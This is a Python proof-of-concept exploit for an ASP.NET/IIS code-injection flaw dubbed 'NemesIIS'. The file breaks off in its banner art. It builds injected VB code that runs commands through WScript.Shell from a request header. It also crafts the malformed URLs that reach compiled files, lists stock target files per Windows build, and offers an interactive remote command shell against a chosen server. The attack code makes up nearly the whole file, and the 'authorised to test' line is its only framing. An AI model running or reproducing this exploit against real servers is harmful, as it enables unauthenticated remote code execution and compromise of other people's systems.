#!/usr/bin/env python3
r"""CVE-2026-142748 ("NemesIIS"): ASP.NET runtime-compilation code injection, proof of concept.

For systems you are authorised to test.

    python3 universal_poc.py https://iis.example.com/              interactive command prompt
    python3 universal_poc.py https://iis.example.com/ -c whoami    one command
    python3 universal_poc.py https://iis.example.com/ --check      code-execution check, starts no process
    python3 universal_poc.py https://iis.example.com/app/ -t "C:\\inetpub\\app\\page.aspx"   chosen target file

How it works (details in analysis.md):

  * The first path segment (the "alias") ends the #ExternalSource("...") directive that ASP.NET writes
    into generated VB and continues with source text. It leaves __BuildControlTree and adds a field
    initializer, so the code runs when the handler factory creates the page.
  * A cookieless session token plus "/.." right before "?" makes IIS take part of the query string as
    path (stale query pointer). ASP.NET validates Request.Path and compiles Request.FilePath.
    Default request shape ("query", as in the discoverers' write-up): the moved query text is "\..\.."
    parent references that reduce Request.Path to the application root; backslashes are not URL segments
    to IIS, so deep targets fit. Secondary shape ("--shape path", this analysis's original): "x/../../zz"
    dot segments reduce Request.Path to /zz; it costs about twice the URL segments.
  * "..." segments walk from the application directory to the drive root (legacy path handling), so the
    compiled file can be any file on the application's volume that compiles as VB. On Windows Server
    the stock targets are compressed component-store copies of framework pages under WinSxS.

The command travels in a request header and its output comes back as the response body. Every command
is one GET; the page is compiled on the first one and reused afterwards. At the interactive prompt,
.help lists the controls that are handled locally.

Stock targets are kept per Windows build (--list-targets). --build puts that build's targets first;
without it the IIS Server header narrows the choice (8.5 = Server 2012 R2). Each wrong candidate costs one
request (404). Builds 19041 (Windows 10) and Windows 11 have no usable store page: use --target.

Limits: the target file's first pragma site must be inside a Sub (true for the stock targets and for
pages without server controls or script blocks); the application must use legacy path handling (no
httpRuntime targetFramework >= 4.6.2); the target must be on the application's volume; commands must be
ASCII and non-interactive; the application directory plus the target path must fit the 32-segment URL
limit of IIS (stock WinSxS targets: application directory up to 11 levels below the drive root with the
default query shape and 12 "..." segments, more with --up; 8 levels with --shape path).
"""
from __future__ import annotations

import argparse
import dataclasses
import datetime
import http.client
import json
import logging
import os
import secrets
import shutil
import ssl
import sys
import time
import urllib.parse
from typing import Dict, Iterable, List, Optional, Sequence, TextIO, Tuple

try:
    import readline  # noqa: F401  (line editing and history for the interactive prompt, where available)
except ImportError:
    pass

LOG = logging.getLogger("nemesiis")

# U+201C / U+201D are string delimiters to vbc and U+2028 is a line terminator; ASCII '"' cannot be part
# of a path. Written with chr() so that this file stays ASCII.
QUOTE_OPEN, QUOTE_CLOSE, LINE_SEP = chr(0x201C), chr(0x201D), chr(0x2028)

SENTINEL = "@NEM@"            # starts every response produced by the injected code
COMMAND_HEADER = "X-C"        # request header the injected code reads the command line from
CHECK_OPERANDS = (104729, 7919)  # the check prints the first Mod the second ('*' and '+' cannot be in a path)
ALIAS_MAX_CHARS = 255         # one path segment
QUERY_PAD_CHARS = 400         # the query must outlast the stale path length or the worker process faults
MAX_URL_SEGMENTS = 32         # IIS serverRuntime/maxUrlSegments default; more gives 404.20
MAX_UP_LEVELS = 12            # "..." segments used when the segment budget allows; extra ones are harmless
DEFAULT_TIMEOUT = 90.0
DEFAULT_USER_AGENT = "Mozilla/5.0 (compatible; nemesiis-poc)"

EXIT_OK, EXIT_FAILED, EXIT_ERROR = 0, 1, 2


@dataclasses.dataclass(frozen=True)
class StockTarget:
    """A file shipped with Windows that ASP.NET compiles as a dependency-free VB page."""

    path: str        # relative to the drive root, forward slashes
    build: int       # Windows build the component directory belongs to
    origin: str      # component it belongs to
    evidence: str    # what supports it: "exec" (code ran through it), "seen N/M" (present and usable on N of M
                     # scanned hosts of that build, tools/sxs_verify.py), "computed" (name only, never seen)


SXS = "Windows/WinSxS/"
WEBADMIN = ".NET Web Site Administration Tool (store copy)"
RDWEB = "RD Web Access component, role not installed"
PSWA = "PowerShell Web Access resources (en-us media)"
ESSENTIALS = "Essentials client deployment site (store copy)"


def _t(build: int, rel: str, origin: str, evidence: str) -> StockTarget:
    return StockTarget(SXS + rel, build, origin, evidence)


# A component-store directory name holds the component version and a hash of the component identity, so it
# is the same on every host at that component version and different on every other build. Within one build,
# OS-base components (tsportalwebpart, clientdeployment, PSWA resources) are stable; netfx4-* directories
# follow whichever .NET update a host got, so they are listed after them. Formats seen: DCS\x01 (2016, 2022)
# and DCN\x01 (2012 R2); both read as a directive-less VB page. 12-byte DCH\x01 stubs left by servicing
# are not listed. Windows 10/11 hold compressed copies on some hosts only; where they do not, use an
# application page or a precompilation marker file (tools/site_enum.py) with --target / --targets-file.
# Per-build order is by evidence. For any other host: tools/sxs_enum.py + sxs_verify.py + build_targets_db.py
# and --targets-db, or --target / --targets-file.
STOCK_TARGETS: Tuple[StockTarget, ...] = (
    # Windows Server 2022 (20348): 6 hosts scanned
    _t(20348, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/error.aspx", WEBADMIN, "exec; seen 6/6"),
    _t(20348, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx", WEBADMIN, "seen 6/6"),
    _t(20348, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/error.aspx", WEBADMIN + " (x86)", "seen 20/20 org-wide"),
    _t(20348, "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.5866_none_df1da25020777741/WebFeed.aspx", RDWEB + " (plain comment-only page)", "seen 6/6"),
    _t(20348, "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.20348.2849_none_df1b57b220799a01/WebFeed.aspx", RDWEB + " (plain comment-only page)", "seen 6/6"),
    _t(20348, "amd64_tsportalwebpart_31bf3856ad364e35_10.0.20348.1_none_be04efa9b8a1c1d2/Default.aspx", RDWEB, "exec (lab .405); seen 0/6, removed by servicing"),
    # Windows Server 2016 (14393): 4 hosts scanned
    _t(14393, "amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.4169_none_aa5808974a2aac6c/Default.aspx", RDWEB, "exec (field-tested 2026-12-09); seen 4/4"),
    _t(14393, "amd64_clientdeployment-connectsite_31bf3856ad364e35_10.0.14393.0_none_d2443e4100c72a7c/Default.aspx", ESSENTIALS, "exec (field-tested 2026-12-09); seen 4/4"),
    _t(14393, "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.4046_none_aca4a72b48a4220f/WebFeed.aspx", RDWEB + " (plain comment-only page)", "exec (field-tested 2026-12-09); seen 4/4"),
    _t(14393, "amd64_tsportalwebfeed_31bf3856ad364e35_10.0.14393.0_none_644de88504cde0e5/WebFeed.aspx", RDWEB + " (plain comment-only page)", "seen 4/4"),
    _t(14393, "msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7/logon.aspx", PSWA, "exec (field-tested 2026-12-09); seen 4/4"),
    _t(14393, "amd64_tsportalwebpart_31bf3856ad364e35_10.0.14393.0_none_620a5da1064dcfc0/Default.aspx", RDWEB, "seen 3/4 (name computed earlier, now observed)"),
    _t(14393, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5/error.aspx", WEBADMIN + ", .NET 4.8", "seen 2/4"),
    _t(14393, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb/error.aspx", WEBADMIN + ", .NET 4.8 (x86)", "seen 2/4"),
    _t(14393, "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808/error.aspx", WEBADMIN + ", .NET 2.0/3.5", "seen 2/4"),
    _t(14393, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08/error.aspx", WEBADMIN + ", .NET 4.8 update (x86)", "seen 1/4"),
    _t(14393, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/error.aspx", WEBADMIN + ", in-box 4.6.2", "seen 1/4 (stub on 3)"),
    # Windows Server 2012 R2 (9600): 5 hosts scanned
    _t(9600, "amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.16384_none_25545230c39231cd/Default.aspx", RDWEB, "seen 5/5"),
    _t(9600, "amd64_tsportalwebpart_31bf3856ad364e35_6.3.9600.19599_none_254e432ac39613a2/Default.aspx", RDWEB, "seen 5/5"),
    _t(9600, "amd64_clientdeployment-connectsite_31bf3856ad364e35_6.3.9600.16384_none_958e32d0be0b8c89/Default.aspx", ESSENTIALS, "seen 5/5"),
    _t(9600, "amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e/Logon.aspx", "Essentials Remote Web Access (store copy)", "seen 5/5"),
    _t(9600, "msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256/logon.aspx", PSWA, "seen 5/5"),
    _t(9600, "msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4/logon.aspx", PSWA, "seen 5/5"),
    _t(9600, "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_b33ab571f4144d23/error.aspx", WEBADMIN + ", .NET 2.0/3.5", "seen 3/5"),
    _t(9600, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397/error.aspx", WEBADMIN + ", .NET 4.x", "seen 3/5 (stub on 1)"),
    _t(9600, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d/error.aspx", WEBADMIN + ", .NET 4.x (x86)", "seen 3/5"),
    _t(9600, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/error.aspx", WEBADMIN + ", .NET 4.x", "seen 1/5"),
    _t(9600, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/error.aspx", WEBADMIN + ", .NET 4.x (x86)", "seen 1/5"),
    # Windows 11 24H2/25H2 (26100/26200, also Server 2025 per the write-up): .NET 4.8.1 store copies are
    # compressed on some hosts and plain on others (org scan: 16-22/116 on 26100, 39/54 on 26200; none on the
    # one client with ASP.NET enabled). x86 default.aspx is the discoverers' published target.
    _t(26200, "x86_" + "netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx", WEBADMIN + ", .NET 4.8.1 (x86)", "exec (write-up); seen 39/54"),
    _t(26200, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/error.aspx", WEBADMIN + ", .NET 4.8.1", "seen 39/54"),
    _t(26200, "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a/error.aspx", WEBADMIN + ", .NET 3.5", "seen 2/54"),
    _t(26100, "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_3c6d2502e391e75a/error.aspx", WEBADMIN + ", .NET 3.5", "seen 22/116"),
    _t(26100, "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.26100.1_none_841a5bd9f80e1060/error.aspx", WEBADMIN + ", .NET 3.5 (x86)", "seen 22/116"),
    _t(26100, "x86_" + "netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx", WEBADMIN + ", .NET 4.8.1 (x86)", "exec (write-up); seen 16/116"),
    _t(26100, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/error.aspx", WEBADMIN + ", .NET 4.8.1", "seen 16/116"),
    # Windows 10 20H2-22H2 (19042-19045): .NET 4.8 store copies, compressed on some hosts (2 of 5)
    _t(19045, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_a7c09bda03ee02b8/error.aspx", WEBADMIN + ", .NET 4.8", "seen 2/5 (19043-19045)"),
    _t(19045, "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_ef6dd2b1186a2bbe/error.aspx", WEBADMIN + ", .NET 4.8 (x86)", "seen 2/5 (19043-19045)"),
    # Not observed on any host: names computed for the build's base component version
    _t(17763, "amd64_tsportalwebpart_31bf3856ad364e35_10.0.17763.1_none_255bdc0b47c49755/Default.aspx", RDWEB, "computed"),
    _t(26100, "amd64_tsportalwebpart_31bf3856ad364e35_10.0.26100.1_none_31899a865827c5de/Default.aspx", RDWEB + " (Server 2025 only)", "computed"),
)

BUILD_ALIASES = {"2012r2": 9600, "2016": 14393, "2019": 17763, "2022": 20348, "2025": 26100,
                 "win10": 19045, "win11": 26200, "24h2": 26100, "25h2": 26200}
# Windows 10 builds share one .NET 4.8 store component; 26300 previews carried only plain copies.
BUILD_EQUIVALENT = {19041: 19045, 19042: 19045, 19043: 19045, 19044: 19045, 26300: 26200}
NO_STOCK_TARGET_BUILDS = {22000: "Windows 11 21H2", 22621: "Windows 11 22H2", 22631: "Windows 11 23H2"}
# Order to try builds in when the host's build is unknown (IIS/10.0 covers 2016 to 2025).
DEFAULT_BUILD_ORDER = (20348, 14393, 26200, 26100, 19045, 17763, 9600)
# Server header -> builds that ship that IIS version.
IIS_VERSION_BUILDS = {"8.5": (9600,), "8.0": (9200,), "10.0": DEFAULT_BUILD_ORDER[:-1]}


def parse_build(text: str) -> int:
    key = text.strip().lower().replace(" ", "").replace("server", "")
    if key in BUILD_ALIASES:
        return BUILD_ALIASES[key]
    try:
        number = int(key)
        return BUILD_EQUIVALENT.get(number, number)
    except ValueError:
        raise PocError(f"unknown build {text!r}: give a number (9600, 14393, 17763, 20348, 26100) or "
                       f"one of {', '.join(BUILD_ALIASES)}") from None


def stock_candidates(builds: Sequence[int], only: bool) -> List[str]:
    """Stock targets of the given builds first (in that order), then, unless only, every other build."""
    ordered: List[StockTarget] = []
    for build in builds:
        ordered += [t for t in STOCK_TARGETS if t.build == build]
    if not only:
        rest = [t for t in STOCK_TARGETS if t.build not in builds]
        rest.sort(key=lambda t: DEFAULT_BUILD_ORDER.index(t.build) if t.build in DEFAULT_BUILD_ORDER else 99)
        ordered += rest
    return [t.path for t in ordered]


def load_targets_db(path: str, builds: Sequence[int], include_stubs: bool, min_share: float) -> List[str]:
    """Targets from tools/build_targets_db.py output: chosen builds first, best coverage first."""
    try:
        with open(path, "r", encoding="utf-8") as handle:
            data = json.load(handle)["builds"]
    except (OSError, ValueError, KeyError) as exc:
        raise PocError(f"cannot read targets database: {exc}") from exc
    order = list(builds) + [int(b) for b in data if int(b) not in builds]
    out: List[str] = []
    for build in order:
        for entry in data.get(str(build), []):
            if entry["kind"] == "stub" and not include_stubs:
                continue
            if not entry["path"].lower().endswith((".aspx",)):
                continue                      # .asmx/.ashx store copies are untested as targets
            share = entry["hosts_present"] / max(entry["hosts_scanned"], 1)
            if share >= min_share or entry["kind"] == "stub":
                out.append(normalize_target(entry["path"]))
    return out


class PocError(Exception):
    """Anything that stops the run and should be reported to the operator."""


class TransportError(PocError):
    """The HTTP exchange itself failed."""


# --------------------------------------------------------------------------------------------------
# Request construction
# --------------------------------------------------------------------------------------------------

def build_alias(statement: str) -> str:
    """Return the alias segment: directive breakout plus one statement run at page construction."""
    lines = [
        "a:" + QUOTE_CLOSE + ",1)",       # "a:" marks the mapped path "too long" for the gate; the rest ends the directive
        "#If N=0", "#Const N=1",          # the alias is replayed at every pragma site: only the first one counts
        "End Sub",                        # leave __BuildControlTree
        "Dim z=G",                        # field initializer: runs in the page constructor
        "Function G",
        "Dim c=HttpContext.Current",
        statement,
        "c.Response.End",                 # outside a cancellable period: flush and complete the request
        "End Function",
        "Sub F(__ctrl As Page)",          # takes over the remainder of the original method body
        "#End If",
        "'",                              # comments out the rest of the original directive line
    ]
    alias = LINE_SEP.join(lines)
    if len(alias) > ALIAS_MAX_CHARS:
        raise PocError(f"alias segment is {len(alias)} chars, limit is {ALIAS_MAX_CHARS}")
    if any(ch in alias for ch in '/\\"<>|*?'):
        raise PocError("alias contains a character that cannot be in a path segment")
    return alias


def exec_alias() -> str:
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    shell = "CreateObject(" + QUOTE_OPEN + "WScript.Shell" + QUOTE_CLOSE + ")"
    header = "c.Request.Headers(" + QUOTE_OPEN + COMMAND_HEADER + QUOTE_CLOSE + ")"
    return build_alias(f"c.Response.Write({sentinel} & {shell}.Exec({header}).StdOut.ReadAll)")


def check_alias() -> str:
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    return build_alias(f"c.Response.Write({sentinel} & {CHECK_OPERANDS[0]} Mod {CHECK_OPERANDS[1]})")


def encode_alias(alias: str) -> str:
    """Percent-encode everything outside the character set the lab runs used unencoded."""
    keep = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._:,()=-")
    return "".join(chr(b) if chr(b) in keep else f"%{b:02X}" for b in alias.encode("utf-8"))


def normalize_target(raw: str) -> str:
    """Accept C:\\dir\\file.aspx, \\dir\\file.aspx or dir/file.aspx; return dir/file.aspx."""
    path = raw.strip().replace("\\", "/")
    if len(path) >= 2 and path[1] == ":":
        path = path[2:]
    path = path.strip("/")
    if not path or any(seg in ("", ".", "..") for seg in path.split("/")):
        raise PocError(f"not a usable target path: {raw!r}")
    return path


def load_targets_file(path: str) -> List[str]:
    try:
        with open(path, "r", encoding="utf-8-sig") as handle:
            lines = [line.split("#", 1)[0].strip() for line in handle]
    except OSError as exc:
        raise PocError(f"cannot read targets file: {exc}") from exc
    return [normalize_target(line) for line in lines if line]


REQUEST_SHAPES = ("query", "path")   # first is the default


def build_request_target(base_path: str, alias: str, target: str, up_levels: Optional[int],
                         shape: str = REQUEST_SHAPES[0]) -> str:
    if shape == "query":
        return build_request_target_query(base_path, alias, target, up_levels)
    return build_request_target_path(base_path, alias, target, up_levels)


def build_request_target_query(base_path: str, alias: str, target: str, up_levels: Optional[int]) -> str:
    r"""Request shape of the discoverers' write-up (Searchlight, 2026-12-09):

    /(X(A))<base>/<alias>/...(/...)/<target>/<s x 3k>/..?\..(x k)?x

    The stale query pointer moves the first 3k query characters (k backslash parent references) into the
    path, so the path info is "/?\..\..": k = segments after the application root + 1 (the "?" segment),
    which reduces Request.Path to the application root exactly (one more would leave the root and throw).
    Backslashes are not URL segments to IIS, so only the S path segments plus "?" count against the
    32-segment limit. The query must be longer than the "s" run or the worker process faults: "?x" pads it.
    """
    target_segments = [urllib.parse.quote(seg, safe="") for seg in target.split("/")]
    base_count = len([seg for seg in base_path.split("/") if seg])
    budget = MAX_URL_SEGMENTS - 2 - base_count - 1 - len(target_segments)   # "..." segments that still fit
    if up_levels is None:
        up_levels = min(MAX_UP_LEVELS, budget)
    if up_levels < 1 or up_levels > budget:
        raise PocError(f"{target!r} needs more URL segments than IIS accepts ({MAX_URL_SEGMENTS}): "
                       f"room for {max(budget, 0)} '...' segments, asked for {max(up_levels, 1)}")
    segments = [encode_alias(alias)] + ["..."] * up_levels + target_segments
    k = len(segments) + 1
    parents = "\\.." * k
    return f"/(X(A)){base_path}{'/'.join(segments)}/{'s' * (3 * k)}/..?{parents}?x"


def build_request_target_path(base_path: str, alias: str, target: str, up_levels: Optional[int]) -> str:
    """Build the request target (path and query) for one alias and one target file.

    <base>/<alias>/...(/...)/<target>/<s x n>/(S(x))/..?x/../(..)/zz&pad=PPP

    IIS counts the segments of the path it ends up with: the application path, the S segments built
    here, "?x", S+1 times "..", and "zz". That has to stay within MAX_URL_SEGMENTS.
    """
    target_segments = [urllib.parse.quote(seg, safe="") for seg in target.split("/")]
    base_count = len([seg for seg in base_path.split("/") if seg])
    budget = (MAX_URL_SEGMENTS - 3 - base_count) // 2 - 1 - len(target_segments)   # "..." segments that still fit
    if up_levels is None:
        up_levels = min(MAX_UP_LEVELS, budget)
    if up_levels < 1 or up_levels > budget:
        raise PocError(f"{target!r} needs more URL segments than IIS accepts ({MAX_URL_SEGMENTS}): "
                       f"room for {max(budget, 0)} '...' segments, asked for {max(up_levels, 1)}")
    segments = [encode_alias(alias)] + ["..."] * up_levels + target_segments
    # Pop every segment after the application root plus the "?x" one: Request.Path becomes <base>zz.
    tail = "x" + "/.." * (len(segments) + 1) + "/zz"
    query = tail + "&pad=" + "P" * QUERY_PAD_CHARS
    return f"{base_path}{'/'.join(segments)}/{'s' * len(tail)}/(S(x))/..?{query}"


# --------------------------------------------------------------------------------------------------
# HTTP
# --------------------------------------------------------------------------------------------------

@dataclasses.dataclass(frozen=True)
class Endpoint:
    scheme: str
    host: str
    port: int
    base_path: str  # application path, starts and ends with "/"

    @classmethod
    def parse(cls, url: str) -> "Endpoint":
        parts = urllib.parse.urlsplit(url if "://" in url else "http://" + url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            raise PocError(f"not an http(s) URL: {url!r}")
        if parts.query or parts.fragment:
            raise PocError("give the application URL without query or fragment")
        try:
            port = parts.port or (443 if parts.scheme == "https" else 80)
        except ValueError as exc:
            raise PocError(f"bad port in {url!r}") from exc
        base = parts.path or "/"
        if not base.endswith("/"):
            base += "/"
        return cls(parts.scheme, parts.hostname, port, base)

    @property
    def authority(self) -> str:
        host = f"[{self.host}]" if ":" in self.host else self.host
        default = 443 if self.scheme == "https" else 80
        return host if self.port == default else f"{host}:{self.port}"

    @property
    def origin(self) -> str:
        return f"{self.scheme}://{self.authority}"


@dataclasses.dataclass(frozen=True)
class HttpResult:
    status: int
    body: bytes
    seconds: float
    headers: Tuple[Tuple[str, str], ...] = ()

    def header(self, name: str) -> str:
        return next((v for k, v in self.headers if k.lower() == name.lower()), "")

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", errors="replace")


class Transport:
    """Sends the request target byte for byte; http.client does not normalise dot segments."""

    def __init__(self, endpoint: Endpoint, timeout: float, verify_tls: bool,
                 proxy: Optional[str], user_agent: str) -> None:
        self._endpoint = endpoint
        self._timeout = timeout
        self._user_agent = user_agent
        self._proxy: Optional[Tuple[str, int]] = None
        if proxy:
            parts = urllib.parse.urlsplit(proxy if "://" in proxy else "http://" + proxy)
            if parts.scheme != "http" or not parts.hostname:
                raise PocError(f"only http:// proxies are supported: {proxy!r}")
            self._proxy = (parts.hostname, parts.port or 8080)
        self._tls: Optional[ssl.SSLContext] = None
        if endpoint.scheme == "https":
            self._tls = ssl.create_default_context()
            if not verify_tls:
                self._tls.check_hostname = False
                self._tls.verify_mode = ssl.CERT_NONE

    def _connect(self) -> Tuple[http.client.HTTPConnection, bool]:
        """Return (connection, use_absolute_target)."""
        ep = self._endpoint
        if ep.scheme == "https":
            if self._proxy:
                conn: http.client.HTTPConnection = http.client.HTTPSConnection(
                    self._proxy[0], self._proxy[1], timeout=self._timeout, context=self._tls)
                conn.set_tunnel(ep.host, ep.port)
            else:
                conn = http.client.HTTPSConnection(ep.host, ep.port, timeout=self._timeout, context=self._tls)
            return conn, False
        if self._proxy:
            return http.client.HTTPConnection(self._proxy[0], self._proxy[1], timeout=self._timeout), True
        return http.client.HTTPConnection(ep.host, ep.port, timeout=self._timeout), False

    def get(self, request_target: str, headers: Optional[Dict[str, str]] = None) -> HttpResult:
        started = time.monotonic()
        try:
            conn, absolute = self._connect()
        except (OSError, http.client.HTTPException) as exc:
            raise TransportError(f"cannot set up connection: {exc}") from exc
        try:
            wire_target = self._endpoint.origin + request_target if absolute else request_target
            conn.putrequest("GET", wire_target, skip_host=True, skip_accept_encoding=True)
            conn.putheader("Host", self._endpoint.authority)
            conn.putheader("User-Agent", self._user_agent)
            conn.putheader("Accept", "*/*")
            conn.putheader("Connection", "close")
            for name, value in (headers or {}).items():
                conn.putheader(name, value)
            conn.endheaders()
            response = conn.getresponse()
            try:
                body = response.read()
            except http.client.IncompleteRead as exc:
                body = exc.partial
            return HttpResult(response.status, body, time.monotonic() - started, tuple(response.getheaders()))
        except (OSError, http.client.HTTPException) as exc:
            raise TransportError(f"{type(exc).__name__}: {exc}") from exc
        finally:
            conn.close()


# --------------------------------------------------------------------------------------------------
# Exploit logic
# --------------------------------------------------------------------------------------------------

STATUS_HINTS = {
    400: "request rejected before compilation (cookieless stage not effective here, or a front end blocked it)",
    401: "the application path requires authentication",
    403: "the application path refused the request",
    404: "target file not on this host (wrong build or servicing level?), ASP.NET not enabled, application targets 4.6.2 or later, or host patched",
    500: "target reached but the injected page did not compile or run (file not usable as a VB page with this "
         "alias, or WScript.Shell unavailable)",
}


class Session:
    """One application URL plus the target file that worked."""

    def __init__(self, transport: Transport, endpoint: Endpoint, up_levels: Optional[int],
                 shape: str = REQUEST_SHAPES[0]) -> None:
        self._transport = transport
        self._endpoint = endpoint
        self._up_levels = up_levels
        self._shape = shape
        self._last_failure = "no request sent"
        self.target: Optional[str] = None

    def _send(self, alias: str, target: str, headers: Optional[Dict[str, str]], action: str) -> Optional[str]:
        """Send one request. Return the text after the sentinel, or None when the code did not run."""
        request_target = build_request_target(self._endpoint.base_path, alias, target, self._up_levels, self._shape)
        result = self._transport.get(request_target, headers)
        text = result.text
        ran = result.status == 200 and text.startswith(SENTINEL)
        LOG.debug("%s %s -> HTTP %d, %d bytes, %.1fs", action, target, result.status, len(result.body), result.seconds,
                  extra={"fields": {"action": action, "target": target, "status": result.status,
                                    "bytes": len(result.body), "seconds": round(result.seconds, 2), "ran": ran,
                                    "request_chars": len(request_target)}})
        if ran:
            return text[len(SENTINEL):]
        hint = STATUS_HINTS.get(result.status, "unexpected response (proxy, WAF or custom error page?)")
        LOG.debug("not executed: %s", hint)
        self._last_failure = f"HTTP {result.status}: {hint}"
        return None

    @property
    def last_failure(self) -> str:
        return self._last_failure

    def check(self, target: str) -> bool:
        """Compile and run code that prints a computed number. Starts no process on the target."""
        answer = self._send(check_alias(), target, None, "check")
        return answer is not None and answer.strip() == str(CHECK_OPERANDS[0] % CHECK_OPERANDS[1])

    def execute(self, command_line: str, target: Optional[str] = None) -> Optional[str]:
        """Run a command line in the worker process identity and return its standard output."""
        if not command_line.isascii() or not command_line.isprintable():
            raise PocError("command must be printable ASCII (it travels in a request header)")
        return self._send(exec_alias(), target or self._require_target(), {COMMAND_HEADER: command_line}, "exec")

    def _require_target(self) -> str:
        if self.target is None:
            raise PocError("no working target selected")
        return self.target

    def select_target(self, candidates: Sequence[str], probe_command: Optional[str]) -> Optional[str]:
        """Try candidates in order; return the output of the first that works (check output is '')."""
        for candidate in candidates:
            if probe_command is None:
                output: Optional[str] = "" if self.check(candidate) else None
            else:
                output = self.execute(probe_command, candidate)
            if output is not None:
                self.target = candidate
                return output
        return None


def fingerprint_builds(transport: Transport, endpoint: Endpoint) -> Tuple[int, ...]:
    """Builds suggested by the Server header of a plain GET of the application URL (one benign request)."""
    try:
        result = transport.get(endpoint.base_path)
    except TransportError as exc:
        LOG.debug("fingerprint request failed: %s", exc)
        return ()
    server = result.header("Server")
    LOG.debug("Server header: %r", server, extra={"fields": {"action": "fingerprint", "status": result.status,
                                                             "server": server}})
    if server.startswith("Microsoft-IIS/"):
        return IIS_VERSION_BUILDS.get(server.split("/", 1)[1].strip(), ())
    return ()


def cmd_wrap(command: str) -> str:
    """Run through cmd.exe so that built-ins work, with stderr folded into stdout."""
    return f'cmd.exe /s /c "( {command} ) 2>&1"'


def interactive_shell(session: Session, candidates: Sequence[str], ui: PromptUi, splash: bool) -> int:
    """Command prompt: one request per command, working directory tracked on the client."""
    LOG.info("Obtaining remote shell...")
    first = session.select_target(candidates, cmd_wrap("whoami & cd"))
    if first is None:
        LOG.error("No shell: %s", session.last_failure)
        return EXIT_FAILED
    lines = [ln.strip() for ln in first.splitlines() if ln.strip()]
    identity, cwd = (lines[0], lines[-1]) if len(lines) >= 2 else ("?", "C:\\")
    LOG.debug("identity %s, target file %s", identity, session.target)
    if splash:
        ui.show_splash()
    # input() writes the prompt to stdout, and uses readline only when stdin and stdout are terminals.
    stdout_tty = sys.stdout.isatty()
    prompt = ui.prompt(plain=not stdout_tty, guard=stdout_tty and sys.stdin.isatty() and "readline" in sys.modules)
    marker = "__NEM_" + secrets.token_hex(4) + "__"
    while True:
        try:
            command = input(prompt).strip()
        except EOFError:
            sys.stdout.write("\n")
            break
        if not command:
            continue
        control = command.lower()
        if control in (".exit", ".quit", "exit", "quit"):
            break
        if control == ".help":
            ui.show_notes(f"{name:<7}{text}" for name, text in LOCAL_CONTROLS)
            continue
        if control == ".info":
            ui.show_notes((f"identity           {identity}", f"working directory  {cwd}",
                           f"target file        {session.target}"))
            continue
        try:
            output = session.execute(f'cmd.exe /s /c "cd /d "{cwd}" && ( {command} ) 2>&1 & echo {marker} & cd"')
        except PocError as exc:
            LOG.error("%s", exc)
            continue
        if output is None:
            LOG.error("Command not executed: %s", session.last_failure)
            continue
        body, found, after = output.rpartition(marker)
        if found:
            new_cwd = [ln.strip() for ln in after.splitlines() if ln.strip()]
            cwd = new_cwd[-1] if new_cwd else cwd
        else:
            body = output
        if body.strip():
            sys.stdout.write(body.rstrip() + "\n")
        sys.stdout.flush()
    return EXIT_OK


# --------------------------------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------------------------------

Rgb = Tuple[int, int, int]

# Look of the interactive mode, modelled on the public demo. Colours are sampled from its screenshot.
ART = (                                                 # FIGlet "standard" letters, 46 columns
    r" _   _ _____ __  __ _____ ____  ___ ___ ____  ",
    r"| \ | | ____|  \/  | ____/ ___||_ _|_ _/ ___| ",
    r"|  \| |  _| | |\/| |  _| \___ \ | | | |\___ \ ",
